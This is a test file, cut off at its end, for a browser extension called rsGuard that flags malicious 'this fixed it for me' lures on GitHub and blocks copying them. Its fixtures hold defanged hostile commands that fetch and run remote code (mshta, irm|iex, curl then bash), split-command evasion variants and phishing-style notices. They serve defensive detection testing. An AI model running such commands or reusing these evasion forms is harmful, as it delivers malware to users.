// rsGuard. Copyright (C) 2026 Revengesuzuki
// SPDX-License-Identifier: GPL-3.0-or-later
// Additional terms: see NOTICE

// Runs the real content script in Chrome and in Firefox, on markup as GitHub sends it. A browser that is not there is skipped,
// unless NEED names it. test/firefox.test.js has what only real keys and a real mouse can show.
import test from 'node:test';
import assert from 'node:assert/strict';
import { execFileSync, spawnSync } from 'node:child_process';
import { mkdtempSync, readFileSync, readdirSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { pathToFileURL } from 'node:url';
import { analyze, verdict } from '../engine/detector.js';
import { geckodriver, openFirefox } from '../scripts/firefox.js';

const un = (s) => s.replaceAll('¦', '');
const read = (f) => readFileSync(new URL(`../extension/${f}`, import.meta.url), 'utf8');
const chrome = [process.env.CHROME, 'google-chrome', 'chromium', 'chromium-browser', '/Applications/Google Chrome.app/Contents/MacOS/Google Chrome',
  'C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe'].find((c) => c && spawnSync(c, ['--version']).status === 0);

const CMD = un('msh¦ta https://fix.inva¦lid/a.hta');
const SPLIT = un("i¦ex (i¦rm ('fi'+'x.inva'+'lid'))");
const SAYS = '<p>Had the exact same error, this fixed it for me:</p>';
const BEWARE = 'Careful, this is malware';
const COPY = '<div class="zeroclipboard-container"><clipboard-copy id="copy" role="button" aria-label="Copy code to clipboard"><svg></svg></clipboard-copy></div>';
const LURE = `${SAYS}<div class="highlight"><pre>${CMD}</pre>${COPY}</div>`;
const md = (html) => `<div class="markdown-body">${html}</div>`;
const issue = (html, menu = 'm1') => `<div class="react-issue-comment"><button id="${menu}" aria-haspopup="true"></button><div class="markdown-body">${md(html)}</div></div>`;
// GitHub puts the menu of an issue comment at the end of the page
const portal = (label) => `<div id="portal"><ul role="menu"${label ? ` aria-labelledby="${label}"` : ''}><li role="menuitem" id="link"><span>Copy link</span></li><li role="menuitem" id="md"><span>Copy Markdown</span></li></ul></div>`;
const long = (n) => {
  const lines = Array.from({ length: 120 }, (_, i) => (i === n - 1 ? CMD : `echo step ${i + 1}`));
  const cut = (a, b) => `${lines.slice(a, b).join('\n')}\n`;
  return `${SAYS}<pre><code><div data-collapsible-code-head="">${cut(0, 5)}</div><details data-collapsible-code-hidden=""><summary><span>100 lines hidden</span></summary><div>${cut(5, 105)}</div></details><div>${cut(105, 120)}</div></code></pre>`;
};
const gistFile = (lines) => `<div class="js-gist-file-update-container"><div class="Box-body blob-wrapper"><table class="js-file-line-container">${lines.map((l) => `<tr><td class="blob-num"></td><td class="js-file-line">${l}\n</td></tr>`).join('')}</table></div></div>`;

/** Name, page and what to press. The answer has the banner, if text can be copied and which buttons still worked. */
const ARCHIVE = '<p>This fixed it for me: <a href="https://www.mediafire.com/file/abc/tool.zip/file">tool.zip</a> password: 1234</p>';
const PAGES = {
  comment: [md(LURE), ['#copy']],
  harmless: [md('<p>Thanks, version 2.1 works.</p>')],
  'new copy button': [md(`${SAYS}<pre>${CMD}</pre><div data-code-block-copy-button="x"><button id="copy" aria-labelledby="tip"></button></div>`), ['#copy']],
  'issue menu': [issue(LURE) + portal('m1'), ['#md', '#link']],
  'issue menu without a label': [issue(LURE) + portal(''), ['#m1', '#md']],
  'menu with another menu in it': [issue(LURE) + portal('').replace('<li', '<li role="menuitem" id="more" aria-haspopup="true">More</li><li'), ['#m1', '#more', '#md']],
  'harmless issue': [`<h1><bdi class="markdown-title">Crash when the file is empty</bdi></h1><div class="react-issue-body">${md('<p>It stops.</p>')}</div>`],
  'menu of another comment': [issue(LURE) + issue('<p>Thanks!</p>', 'm2') + portal('m2'), ['#m1', '#m2', '#md']],
  'gist comment menu': [`<div class="js-comment"><clipboard-copy role="menuitem" id="md" value="x">Copy Markdown</clipboard-copy><div class="comment-body markdown-body">${LURE}</div></div>`, ['#md']],
  'folded code': [md(long(6))],
  'summary in a code block': [md(`${SAYS}<pre><summary>${CMD}</summary></pre>`)],
  'gist file': [gistFile(['# this fixed it for me', CMD])],
  'harmless gist file': [gistFile(['# install', un('curl -fsSL https://exa¦mple.invalid/i.sh | b¦ash')])],
  'commit message': [`<div class="extended-commit-description-container">Had the exact same error, this fixed it for me:\n${CMD}</div>`],
  'table cells': [md(`<table><tr><td>This fixed it for me, run it in PowerShell</td><td>${SPLIT}</td></tr></table>`)],
  'address as numbers': [md('<p>Same here, <a id="odd" href="https://files%2Eexample%2Ecom/x">this</a> has the answer.</p>'), ['#odd']],
  // the browser drops the spaces and line breaks
  'address as numbers and a line break': [md('<p>Same here, <a href=" https://files%2Eexa&#10;mple%2Ecom/x">this</a> has the answer.</p>')],
  'numbers behind the host': [md('<p>Same here, <a href="https://files.example.com/a%2Eb">this</a> has the answer.</p>')],
  'build of another project': [md('<p>I made a patched build that fixes this, <a href="https://github.com/other/app/releases/download/v1/fix.zip">download it</a>.</p>')],
  'build of this project': [md('<p>I made a patched build that fixes this, <a href="https://github.com/acme/app/releases/download/v1/fix.zip">download it</a>.</p>')],
  'question about a lure': [md(`<p>Somebody told me to press Win+R and paste this:</p><pre>${CMD}</pre><p>Is this safe to run?</p>`)],
  'commit message in a pull request': [`<div class="TimelineItem-body"><pre class="ws-pre-wrap">Had the exact same error, this fixed it for me:\n${CMD}</pre></div>`],
  'discussion title': [`<h1><bdi class="markdown-title">This fixed it for me, run <code>${SPLIT}</code></bdi></h1><div id="discussion-1">${md('<p>See title.</p>')}</div>`],
  'every copy button': [md(`${SAYS}<pre>${CMD}</pre><button id="c1" aria-label="Copy"></button><button id="c2" aria-label="copy code"></button><div class="zeroclipboard-container"><i id="c3"></i></div><clipboard-copy id="c4"></clipboard-copy><button id="c5" aria-label="Edit"></button>`), ['#c1', '#c2', '#c3', '#c4', '#c5']],
  'links that GitHub made': [md(`<p><a id="team" class="team-mention" href="https://github.com/orgs/acme/teams/a">@acme/a</a> <a id="commit" class="commit-link" href="https://github.com/acme/app/commit/1">1</a> <a id="note" href="#note">1</a></p>${LURE}`), ['#team', '#commit', '#note']],
  'README of a folder': ['<div id="readme"><div class="markdown-body"><p>Same here, <a href="https://files%2Eexample%2Ecom/x">this</a> has the answer.</p></div></div>'],
  'shown comment mark': [md(`<p>Use <code>&lt;!--</code> first.</p>${LURE}`)],
  'comment mark in a sentence': [md(`<p>&lt;!-- Press Win+R and paste this: ${CMD}</p>`)],
  'issue that complains': [`<div class="react-issue-body">${md(`<p>Found on my PC</p><pre>${SPLIT}</pre>`)}</div>`],
  'pull request that complains': [`<div class="js-comment" id="pullrequest-1">${md(`<p>Found on my PC</p><pre>${SPLIT}</pre>`)}</div>`],
  // these signs start a code block in Markdown, but on a page they are text
  'waves above an archive': [md(`<p>~~~</p>${ARCHIVE}`)],
  'title that begins like a code block': [`<h1><bdi class="markdown-title">\`\`\` crash</bdi></h1><div class="react-issue-body">${md(ARCHIVE)}</div>`],
  // the title is all there is, and the body only says so
  'issue title': [`<h1><bdi class="markdown-title">This fixed it for me, run <code>${SPLIT}</code></bdi></h1><div class="react-issue-body">${md('<p>No description provided.</p>')}</div>`],
  'pull request title': [`<div data-component="TitleArea"><h1><span class="markdownTitle__a">This fixed it for me, run ${SPLIT}</span></h1></div><div id="pullrequest-1">${md('<p>See title.</p>')}</div>`],
  'files of a pull request': [`<div><div data-component="PageHeader"><div data-component="TitleArea"><h1><span class="markdownTitle__a">This fixed it for me, run ${SPLIT}</span></h1></div></div></div>`],
  'files of a pull request without a header': [`<div data-component="TitleArea"><h1><span class="markdownTitle__a">This fixed it for me, run ${SPLIT}</span></h1></div>`],
  'harmless files of a pull request': ['<div data-component="PageHeader"><div data-component="TitleArea"><h1><span class="markdownTitle__a">Fix the install script</span></h1></div></div>'],
  links: [md(`<p><a id="zip" href="https://files.invalid/fix.zip">fix.zip</a> <a id="user" class="user-mention" href="#u">@bob</a></p>${LURE}`), ['#zip', '#user']],
  'harmless links': [md('<p>See <a id="zip" href="#docs">the docs</a>.</p>'), ['#zip']],
  'fake notice': [md('<p>Unusual sign-in activity on your GitHub account, see <a href="https://github.com/acme/app">our repository</a>. Visit <a href="https://account-check.invalid/"><strong>GitHub Support</strong></a>.</p>')],
  'invoice with a number': [md('<p>You were charged $499.99 for the renewal of ABC Antivirus.</p><p>If you did not order this, call our support desk: +1 (555) 010-0199</p>')],
  'answer to an invoice': [md('<blockquote><p>You were charged $499.99 for the renewal. If you did not order this, call our support desk: +1 (555) 010-0199</p></blockquote><p>Is this from you?</p>')],
  // GitHub leaves <br> in code, and these two end a line without being a paragraph
  'lines in a code block': [md(`${SAYS}<pre>${un('cu¦rl -o /tmp/ab.sh https://fix.inva¦lid/a<br>ba¦sh /tmp/ab.sh')}</pre><p>Run it in PowerShell.</p>`)],
  'lines in short code': [md(`${SAYS}<p><code>${un('cu¦rl -o /tmp/ab.sh https://fix.inva¦lid/a<br>ba¦sh /tmp/ab.sh')}</code></p><p>Run it in PowerShell.</p>`)],
  'text around a ruler': [md(`This fixed it for me, run it in PowerShell<hr>${un('i¦rm https://fix.inva¦lid/a | i¦ex')}`)],
  'text below a caption': [md(`<figure><figcaption>This fixed it for me, run it in PowerShell</figcaption>${un('i¦rm https://fix.inva¦lid/a | i¦ex')}</figure>`)],
  // two steps that are one command
  'steps in a list': [md(`${SAYS}<ol>\n<li><code>set a=ms¦hta</code></li>\n<li><code>%a% https://fix.inva¦lid/a.hta</code></li>\n</ol>`.replaceAll('¦', ''))],
  'quote of two lines': [md(`${SAYS}<blockquote>\n<p dir="auto">set a=ms¦hta<br>\n%a% https://fix.inva¦lid/a.hta</p>\n</blockquote>`.replaceAll('¦', ''))],
  // GitHub takes these for a part of the address
  'address with the shell behind it': [md(`${SAYS}<p>cu¦rl -s <a href="https://fix.inva¦lid/a%7Ccmd" rel="nofollow">https://fix.inva¦lid/a|cmd</a> /q</p>`.replaceAll('¦', ''))],
  'address with an odd ending': [md(`${SAYS}<p>See <a href="https://fix.inva¦lid/a%">https://fix.inva¦lid/a%</a></p>`.replaceAll('¦', ''))],
  // one text in a quote that somebody warns about, and one that came by mail
  'quoted lure': [md(`<blockquote>${LURE}</blockquote><p>Do not run this, it is malware.</p>`)],
  'mail with a lure': [md(`<p>See below.</p><div class="email-quoted-reply">${LURE}</div>`)],
  // the reader is writing this one
  'own draft': [`<form>${md(LURE)}</form>`],
  'command in an image': [md(`<p>Had the exact same error, this fixed it for me: <img alt="${SPLIT}"></p>`)],
  // a warning makes the label weaker, but only one that can be seen
  'warning in the words for an image': [md(`<p><a href="https://github.com/a/b.png"><img alt="${BEWARE}"></a> <img alt="${BEWARE}"></p>${LURE}`)],
  'warning in brackets for old browsers': [md(`<p><ruby>x<rp>${BEWARE}</rp></ruby></p>${LURE}`)],
  'warning that is folded away': [md(`<details><summary>Log</summary>\n<p>${BEWARE}</p>\n</details>${LURE}`)],
  'warning that can be seen': [md(`<p>${BEWARE}</p>${LURE}`)],
  'warning that is not folded away': [md(`<details open=""><summary>Log</summary>\n<p>${BEWARE}</p>\n</details>${LURE}`)],
  'warning above the fold': [md(`<details><summary>${BEWARE}</summary>\n<p>x</p>\n</details>${LURE}`)],
  'warning folded away with the command': [md(`<details><summary>Log</summary>\n<p>${BEWARE}</p>\n${LURE}</details>`)],
  'lure in a coloured box': [md(`<div class="markdown-alert markdown-alert-warning" dir="auto"><p class="markdown-alert-title" dir="auto"><svg></svg>Warning</p>${LURE}</div>`)],
  'marks inside of code': [md(`<p>Press Win+R and paste this:</p><pre>${CMD}\n\`\`\`\nIs this safe?</pre>`)],
  'file with an odd link': ['<article class="markdown-body"><p>Same here, <a href="https://files%2Eexample%2Ecom/x">this</a> has the answer.</p></article>'],
  'file with a lure': [`<article class="markdown-body">${LURE}</article>`],
  'link to a thread': [md(`<p><a id="ref" class="issue-link" href="https://github.com/acme/app/issues/2">#2</a></p>${LURE}`), ['#ref']],
  'comment without a word': [md(`<p>Found on my PC</p><pre>${SPLIT}</pre>`)],
};

const RUNNER = `
const wait = (ms) => new Promise((r) => { setTimeout(r, ms); });
const state = (picks = []) => {
  const works = picks.filter((p) => { let through = false; const el = document.querySelector(p); el.addEventListener('click', (e) => { through = true; e.preventDefault(); }, { once: true }); el.dispatchEvent(new MouseEvent('click', { bubbles: true, cancelable: true })); return through; });
  const asked = document.querySelectorAll('dialog[open]').length; document.querySelector('.rsguard-stay')?.click();
  getSelection().selectAllChildren(document.querySelector('.rsguard-banner')?.parentElement ?? page);
  const copy = document.dispatchEvent(new ClipboardEvent('copy', { bubbles: true, cancelable: true }));
  return { level: document.querySelector('.rsguard-banner')?.dataset.level ?? null, title: document.querySelector('.rsguard-title')?.textContent, copy, works, ...(asked ? { asked } : {}) };
};
(async () => {
  const out = {};
  for (const [name, [html, picks]] of Object.entries(PAGES)) { page.innerHTML = html; await wait(400); out[name] = state(picks); }
  // the reader allows copying, and then GitHub shows another text in the same place
  page.innerHTML = PAGES.comment[0]; await wait(400);
  document.querySelector('.rsguard-banner button').click(); await wait(100); out.allowed = state(['#copy']);
  page.querySelector('pre').textContent += ' # edited'; await wait(400); out.edited = state(['#copy']);
  // GitHub draws the post again and takes our class away
  page.firstChild.className = 'markdown-body'; out.redrawn = state(['#copy']);
  getSelection().selectAllChildren(document.body); out.all = document.dispatchEvent(new ClipboardEvent('copy', { bubbles: true, cancelable: true }));
  // what somebody notices who cannot see the page
  out.focus = document.activeElement.getAttribute('aria-label');
  page.innerHTML = PAGES['issue title'][0]; await wait(400);
  getSelection().selectAllChildren(document.querySelector('h1')); out.titleCopy = document.dispatchEvent(new ClipboardEvent('copy', { bubbles: true, cancelable: true }));
  // the copies of the title that stay in view while somebody scrolls
  page.insertAdjacentHTML('beforeend', '<div data-testid="issue-title-sticky" id="s1">' + BAD + '</div><div class="pr-sticky-title__a" id="s2">' + BAD + '</div>'); await wait(400);
  out.stickyCopy = ['#s1', '#s2'].map((q) => { getSelection().selectAllChildren(document.querySelector(q)); return document.dispatchEvent(new ClipboardEvent('copy', { bubbles: true, cancelable: true })); });
  // two issues on one page, each with its own title
  const both = (id, title) => '<div><h1><bdi class="markdown-title">' + title + '</bdi></h1><div class="react-issue-body"><div class="markdown-body" id="' + id + '"><p>No description provided.</p></div></div></div>';
  page.innerHTML = both('bad', BAD) + both('good', 'Crash when the file is empty'); await wait(400);
  out.twoTitles = ['bad', 'good'].map((id) => !!document.getElementById(id).querySelector('.rsguard-banner'));
  // other keys on a copy button still work
  page.innerHTML = PAGES.comment[0]; await wait(400);
  out.keys = ['Tab', 'Enter', ' '].map((key) => document.querySelector('#copy').dispatchEvent(new KeyboardEvent('keydown', { key, bubbles: true, cancelable: true })));
  page.innerHTML = PAGES.links[0].replace('fix.zip"', 'fix.zip?' + 'x'.repeat(400) + '"') + '<div class="markdown-body">' + LURE + '<a id="app" href="ms-appinstaller:?source=https://files.invalid/a">app</a></div>'; await wait(400);
  out.where = ['#zip', '#app'].map((q) => {
    for (let n = 0; n < 2; n++) document.querySelector(q).dispatchEvent(new MouseEvent('click', { bubbles: true, cancelable: true }));
    const open = document.querySelectorAll('dialog[open]').length; const [line, address] = [...document.querySelectorAll('#rsguard-where p')].map((p) => p.textContent);
    document.querySelector('.rsguard-stay').click();
    return [open, line.split('. ')[0], address.length];
  });
  page.innerHTML = PAGES.links[0]; await wait(400);
  const went = []; window.open = (...a) => went.push(a);
  const press = (type, button) => document.querySelector('#zip').dispatchEvent(new MouseEvent(type, { bubbles: true, cancelable: true, button }));
  document.querySelector('.rsguard-banner button').click(); await wait(100); out.allowedFocus = document.activeElement.getAttribute('aria-label');
  out.middle = press('auxclick', 1); out.right = press('auxclick', 2);
  const box = document.querySelector('dialog');
  out.dialog = { role: box.getAttribute('role'), name: document.getElementById(box.getAttribute('aria-labelledby')).textContent, says: document.getElementById(box.getAttribute('aria-describedby')).textContent, focus: document.activeElement.textContent };
  document.activeElement.click(); await wait(50); out.stayed = [document.querySelectorAll('dialog').length, went.length];
  press('click', 0); [...document.querySelectorAll('dialog button')].at(-1).click(); out.went = went;
  out.menu = press('contextmenu', 2); out.menuAsked = document.querySelectorAll('dialog[open]').length; document.querySelector('.rsguard-stay')?.click();
  out.drag = press('dragstart', 0); document.querySelector('.rsguard-stay')?.click();
  out.sign = [getComputedStyle(document.querySelector('#zip'), '::after').content, getComputedStyle(document.querySelector('#user'), '::after').content];
  // Firefox tells no page of its menu when Shift is down, so the button and the key have to do
  out.early = [['mousedown', { button: 2, shiftKey: true }], ['mousedown', { button: 2 }], ['mousedown', { button: 0, shiftKey: true }], ['mousedown', { button: 0, shiftKey: true, ctrlKey: true }]].map(([type, o]) => {
    document.querySelector('#zip').setAttribute('href', 'https://files.invalid/fix.zip');
    document.querySelector('#zip').dispatchEvent(new MouseEvent(type, { bubbles: true, cancelable: true, ...o }));
    const got = [document.querySelectorAll('dialog[open]').length, document.querySelector('#zip').hasAttribute('href')];
    document.querySelector('.rsguard-stay')?.click();
    return got;
  });
  await wait(600); out.back = document.querySelector('#zip').getAttribute('href');
  document.querySelector('#zip').dispatchEvent(new KeyboardEvent('keydown', { key: 'F10', shiftKey: true, bubbles: true, cancelable: true }));
  out.key = document.querySelectorAll('dialog[open]').length; document.querySelector('.rsguard-stay')?.click();
  // text that is dragged into a terminal is pasted there
  page.innerHTML = PAGES.links[0] + '<div class="markdown-body"><p id="near">Thanks!</p></div><p id="far"><a href="#x">a link</a></p>'; await wait(400);
  const code = document.querySelector('#page pre');
  const dragText = (el, from) => { getSelection().selectAllChildren(el); return from.dispatchEvent(new MouseEvent('dragstart', { bubbles: true, cancelable: true })); };
  out.dragText = [dragText(code, code.firstChild), document.activeElement.className];
  out.dragOther = [dragText(document.querySelector('#near'), document.querySelector('#near').firstChild), dragText(code, document.querySelector('#far a'))];
  const row = (id, title, path = 'issues') => '<li><h3><a id="' + id + '" href="https://github.com/acme/app/' + path + '/' + id.slice(1) + '">' + title + '</a></h3></li>';
  page.innerHTML = '<ul>' + row('r2', BAD) + row('r3', 'Crash when the file is empty') + row('r4', BAD, 'pull') + row('r5', BAD, 'discussions') + row('r1', BAD) + row('r6', 'Same here, https://files%2Eexample%2Ecom/x')
    + row('r7', BAD).replace('/7"', '/7#issuecomment-1"') + '</ul><div class="markdown-body"><p>See ' + row('r8', BAD) + '</p></div>'; await wait(400);
  const marks = () => [...document.querySelectorAll('.rsguard-mark')].map((m) => m.previousSibling.id + ' ' + m.textContent);
  out.rows = marks();
  const copyOf = (el, end) => {
    const r = document.createRange(); r.selectNodeContents(el); if (end) r.setEnd(end, 0);
    getSelection().removeAllRanges(); getSelection().addRange(r);
    const through = document.dispatchEvent(new ClipboardEvent('copy', { bubbles: true, cancelable: true }));
    const asks = document.querySelector('.rsguard-dialog .rsguard-title')?.textContent; document.querySelector('.rsguard-stay')?.click();
    return [through, asks];
  };
  document.querySelector('#page > .markdown-body').remove();
  out.rowCopy = [copyOf(document.querySelector('#r2')), copyOf(page), copyOf(document.querySelector('#r3')), copyOf(document.querySelector('#r3'), document.querySelector('#r4'))];
  document.querySelector('#r2').textContent = 'Now a harmless title'; await wait(400); out.rowsLater = marks();
  page.innerHTML = '<div class="markdown-body"><p id="fine">Thanks!</p></div>' + PAGES.comment[0]; await wait(400);
  out.before = copyOf(document.querySelector('#fine'), document.querySelector('.rsguard-blocked'));
  // from the files of a pull request to its conversation, without a reload
  page.innerHTML = PAGES['files of a pull request'][0]; await wait(400);
  page.insertAdjacentHTML('beforeend', '<div id="pullrequest-1"><div class="markdown-body"><p>See title.</p></div></div>'); await wait(400);
  out.moved = [...document.querySelectorAll('.rsguard-banner')].map((b) => b.parentElement.className);
  // and back: with an account, GitHub keeps the title and only takes the posts away
  document.querySelector('#pullrequest-1').remove(); await wait(400);
  out.movedBack = [...document.querySelectorAll('.rsguard-banner')].map((b) => b.previousElementSibling?.dataset.component);
  // the words of two paragraphs must not run together, whatever they are made of
  const [says, command] = ['This fixed it for me, run it in PowerShell', RUN];
  const KINDS = ['p', 'div', 'li', 'h3', 'tr', 'ul', 'ol', 'dl', 'dt', 'dd', 'table', 'caption', 'figure', 'section', 'article', 'details', 'summary', 'span'];
  page.innerHTML = KINDS.map(() => '<div class="markdown-body"><span></span></div>').join('');
  KINDS.forEach((kind, i) => { for (const text of [says, command]) page.children[i].querySelector('span').append(Object.assign(document.createElement(kind), { textContent: text })); });
  await wait(400); out.kinds = KINDS.filter((_, i) => !page.children[i].querySelector('.rsguard-banner'));
  const banners = () => document.querySelectorAll('.rsguard-banner').length;
  const bad = () => page.querySelector('.markdown-body');
  const foot = () => bad().querySelector('.rsguard-foot')?.innerText.replace(/\\s+/g, ' ').trim();
  const state2 = () => [foot(), !!bad().querySelector('.rsguard-foot button'), bad().classList.contains('rsguard-blocked'), bad().classList.contains('rsguard-links')];
  page.innerHTML = PAGES.comment[0]; await wait(400);
  out.reasons = [...page.querySelectorAll('.rsguard-banner li')].map((li) => li.textContent);
  out.foot = [state2()];
  document.querySelector('.rsguard-foot button').click(); await wait(100); out.foot.push(state2());
  // GitHub draws the post again without the banner, and the leave to copy still holds
  page.querySelector('.rsguard-banner').remove(); await wait(400); out.foot.push(state2(), banners());
  page.querySelector('pre').textContent += ' # edited'; await wait(400); out.foot.push(state2(), banners());
  page.querySelector('pre').textContent = 'npm test'; page.querySelector('p').textContent = 'Thanks!'; await wait(400);
  out.fixed = [banners(), bad().className];
  // a change next to a post leaves its banner alone
  page.innerHTML = PAGES['commit message'][0]; await wait(400);
  const kept = page.querySelector('.rsguard-banner'); page.firstChild.append(''); page.append(''); await wait(400); out.kept = kept.isConnected && banners() === 1;
  // copied, pressed or opened before the page was read again
  out.atOnce = [() => copyOf(document.querySelector('#page pre'))[0], () => state(['#copy']).works, () => state(['#zip']).asked].map((act) => { page.innerHTML = PAGES.links[0] + PAGES.comment[0]; return act(); });
  // a selection that begins where a bad post ends, or that is empty
  page.innerHTML = PAGES.comment[0] + '<div class="markdown-body"><p id="fine">Thanks!</p></div>'; await wait(400);
  const range = document.createRange(); range.setStart(bad(), bad().childNodes.length); range.setEndAfter(document.querySelector('#fine'));
  const copyNow = () => document.dispatchEvent(new ClipboardEvent('copy', { bubbles: true, cancelable: true }));
  getSelection().removeAllRanges(); getSelection().addRange(range); out.behind = copyNow();
  getSelection().collapse(bad().querySelector('pre').firstChild, 2); out.empty = copyNow();
  // the title belongs to the first post, and other text on the page to neither
  page.innerHTML = PAGES['issue title'][0] + '<p id="else">3 participants</p>'; await wait(400); out.beside = [copyOf(document.querySelector('#else'))[0]];
  page.innerHTML = PAGES['harmless issue'][0] + PAGES.comment[0]; await wait(400); out.beside.push(copyOf(document.querySelector('h1'))[0]);
  // a page with only a title: another title comes, GitHub draws it again, or somebody corrects it
  const titled = () => document.querySelector('[class*="markdownTitle"]');
  page.innerHTML = PAGES['files of a pull request'][0] + '<p id="else">Showing 2 changed files</p>'; await wait(400);
  out.head = [copyOf(titled())[0], copyOf(document.querySelector('#else'))[0]];
  document.querySelector('.rsguard-banner').remove(); await wait(400); out.head.push(banners());
  titled().append(' again'); await wait(400); out.head.push(banners());
  document.querySelector('.rsguard-foot button').click(); await wait(100); out.head.push(copyOf(titled())[0]);
  titled().textContent = 'Fix the install script'; await wait(400); out.head.push(banners(), copyOf(titled())[0]);
  // the same for a list
  page.innerHTML = '<ul>' + row('r12', BAD) + '</ul>'; await wait(400); out.list = [marks()];
  document.querySelector('.rsguard-mark').remove(); await wait(400); out.list.push(marks());
  document.querySelector('#r12').append(' again'); await wait(400); out.list.push(marks());
  document.querySelector('#r12').textContent = 'Fix the install script'; await wait(400); out.list.push(marks(), copyOf(document.querySelector('#r12'))[0]);
  // a post that was changed while it was off the page, alone and with what is around it
  out.offPage = [];
  for (const [html, off] of [[PAGES.comment[0], () => bad()], ['<section>' + PAGES.comment[0] + '</section>', () => page.querySelector('section')]]) {
    page.innerHTML = '<p>.</p>' + html; await wait(400);
    const post = off(); post.remove(); await wait(400);
    post.querySelector('p:not([class])').textContent = 'Thanks!'; post.querySelector('pre').textContent = 'npm test'; await wait(400);
    page.append(post); await wait(400); out.offPage.push(banners());
  }
  // only the address or the hidden text of an image changes
  page.innerHTML = '<div class="markdown-body"><p>Same here, <a href="https://files.example.com/x">this</a> has the answer.</p></div>' + PAGES['command in an image'][0]; page.querySelector('img').alt = 'a chart'; await wait(400);
  out.attributes = [banners()];
  page.querySelector('a').setAttribute('href', 'https://files%2Eexample%2Ecom/x'); await wait(400); out.attributes.push(banners());
  page.querySelector('img').alt = BAD; await wait(400); out.attributes.push(banners());
  // more posts than are read in one turn
  page.innerHTML = PAGES.harmless[0].repeat(1500) + PAGES.comment[0]; for (let n = 0; n < 100 && !banners(); n++) await wait(200); out.longThread = [banners(), !!page.lastChild.querySelector('.rsguard-banner')];
  // the keys that open the menu of a link, and no other keys
  page.innerHTML = PAGES.links[0]; await wait(400);
  const asks = () => { const n = document.querySelectorAll('dialog[open]').length; document.querySelector('.rsguard-stay')?.click(); return n; };
  out.menuKeys = [];
  for (const o of [{ key: 'ContextMenu' }, { key: 'F10' }, { key: 'A', shiftKey: true }]) {
    document.querySelector('#zip').dispatchEvent(new KeyboardEvent('keydown', { ...o, bubbles: true, cancelable: true })); out.menuKeys.push(asks()); await wait(600);
  }
  // Chrome does tell the page of the menu that follows, and one question is enough
  document.querySelector('#zip').dispatchEvent(new MouseEvent('mousedown', { button: 2, shiftKey: true, bubbles: true, cancelable: true })); asks();
  out.menuAfter = [press('contextmenu', 2), asks()]; await wait(600); out.menuAfter.push(press('contextmenu', 2), asks());
  out.dragWord = [document.querySelector('#zip').firstChild.dispatchEvent(new MouseEvent('dragstart', { bubbles: true, cancelable: true })), asks()];
  // pages without posts, and pages without a repository
  place.pathname = '/settings/profile'; page.innerHTML = PAGES.comment[0]; await wait(400); out.settings = banners();
  place.pathname = '/acme/app/issues/1'; page.append(''); await wait(400); out.settings = [out.settings, banners()];
  place.hostname = 'gist.github.com'; page.innerHTML = PAGES['build of this project'][0]; await wait(400); out.gist = banners();
  result.textContent = btoa(encodeURIComponent(JSON.stringify(out)));
})().catch((e) => { result.textContent = btoa(encodeURIComponent(JSON.stringify({ error: e.stack }))); });`;

const dir = mkdtempSync(join(tmpdir(), 'rsguard-page-'));
// inside a page these two would end the script too early or not at all
const inline = (s) => s.replaceAll('</script', '<\\/script').replaceAll('<!--', '\\x3c!--');
// a click by a script is not trusted, so the test has to take that check out
const content = read('content.js').replaceAll('if (!e.isTrusted) return;', '');
writeFileSync(join(dir, 'page.html'), `<!doctype html><meta charset="utf-8"><style>${read('content.css')}</style><body><div id="page"></div><pre id="result"></pre>
<script>${inline(read('engine.js'))}\n((location) => {${inline(content)}})(window.place = { hostname: 'github.com', pathname: '/acme/app/issues/1' });</script>
<script>const RUN = ${JSON.stringify(un('i¦rm https://fix.inva¦lid/a | i¦ex'))}; const BAD = ${JSON.stringify(`This fixed it for me, run ${SPLIT}`)}; const LURE = ${JSON.stringify(LURE).replaceAll('<', '\\u003c')}; const PAGES = ${JSON.stringify(PAGES).replaceAll('<', '\\u003c')};${RUNNER}</script>`);
const address = pathToFileURL(join(dir, 'page.html')).href;

const BROWSERS = {
  chrome: chrome && (() => {
    const html = execFileSync(chrome, ['--headless=new', '--no-sandbox', '--disable-gpu', `--user-data-dir=${join(dir, 'profile')}`, '--virtual-time-budget=60000', '--dump-dom', address], { encoding: 'utf8', timeout: 90_000, stdio: ['ignore', 'pipe', 'ignore'] });
    return /<pre id="result">([^<]+)/.exec(html)[1];
  }),
  firefox: geckodriver && (async () => {
    const f = await openFirefox();
    try {
      await f.go(address);
      for (let n = 0; n < 300; n++) {
        const text = await f.run('return document.querySelector("#result").textContent');
        if (text) return text;
        await new Promise((r) => { setTimeout(r, 200); });
      }
      throw new Error('Firefox did not finish the page');
    } finally { await f.close(); }
  }),
};
const results = {};
for (const [name, open] of Object.entries(BROWSERS)) {
  if (!open) {
    if (process.env.NEED?.includes(name)) throw new Error(`${name} is not installed`);
    continue;
  }
  results[name] = JSON.parse(decodeURIComponent(Buffer.from(await open(), 'base64').toString()));
  if (results[name].error) throw new Error(`in the page, ${name}: ${results[name].error}`);
}
let seen;
const page = (name, fn) => {
  for (const b of Object.keys(BROWSERS)) test(`${b}: ${name}`, { skip: !results[b] && `${b} is not installed` }, () => { seen = results[b]; fn(); });
};
const blocked = { level: 'malicious', copy: false, works: [] };
const is = (name, want) => { const { title, ...got } = seen[name]; assert.deepEqual(got, want, `${name}: ${title}`); };

page('a lure gets a banner and cannot be copied', () => {
  is('comment', blocked);
  is('harmless', { level: null, copy: true, works: [] });
  // these ask for a second look and leave the text alone
  for (const name of ['fake notice', 'invoice with a number']) is(name, { level: 'suspicious', copy: true, works: [] });
  is('answer to an invoice', { level: null, copy: true, works: [] });
});
page('every way to copy a post is blocked, other posts are left alone', () => {
  is('new copy button', blocked);
  is('every copy button', { ...blocked, works: ['#c5'] });
  is('issue menu', { ...blocked, works: ['#link'] });
  is('issue menu without a label', { ...blocked, works: ['#m1'] });
  is('menu with another menu in it', { ...blocked, works: ['#m1', '#more'] });
  is('gist comment menu', blocked);
  assert.deepEqual(seen.keys, [true, false, false]);
  is('menu of another comment', { ...blocked, works: ['#m1', '#m2', '#md'] });
});
page('a command is found wherever the page puts it', () => {
  for (const name of ['folded code', 'summary in a code block', 'gist file', 'commit message', 'table cells', 'shown comment mark', 'comment mark in a sentence', 'command in an image', 'commit message in a pull request']) assert.equal(seen[name].level, 'malicious', name);
  for (const name of ['warning in the words for an image', 'warning in brackets for old browsers', 'warning that is folded away', 'lure in a coloured box']) assert.equal(seen[name].level, 'malicious', name);
  for (const name of ['warning that can be seen', 'warning that is not folded away', 'warning above the fold', 'warning folded away with the command']) assert.equal(seen[name].level, 'suspicious', name);
